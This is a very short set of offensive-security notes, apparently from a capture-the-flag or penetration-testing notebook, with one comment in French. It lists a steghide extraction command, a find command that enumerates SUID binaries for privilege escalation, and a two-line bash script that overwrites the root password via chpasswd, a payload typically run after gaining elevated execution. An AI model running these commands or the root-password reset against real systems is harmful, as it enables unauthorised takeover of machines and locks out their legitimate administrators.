steghide extract -sf image-name.jpg


find / -perm -u=s -type f 2>/dev/null -exec ls -l {} \; (Rechercher des fichiers commandes avec SUID disponible)


#!/bin/bash
echo root:Aa@1234567890 | /usr/sbin/chpasswd
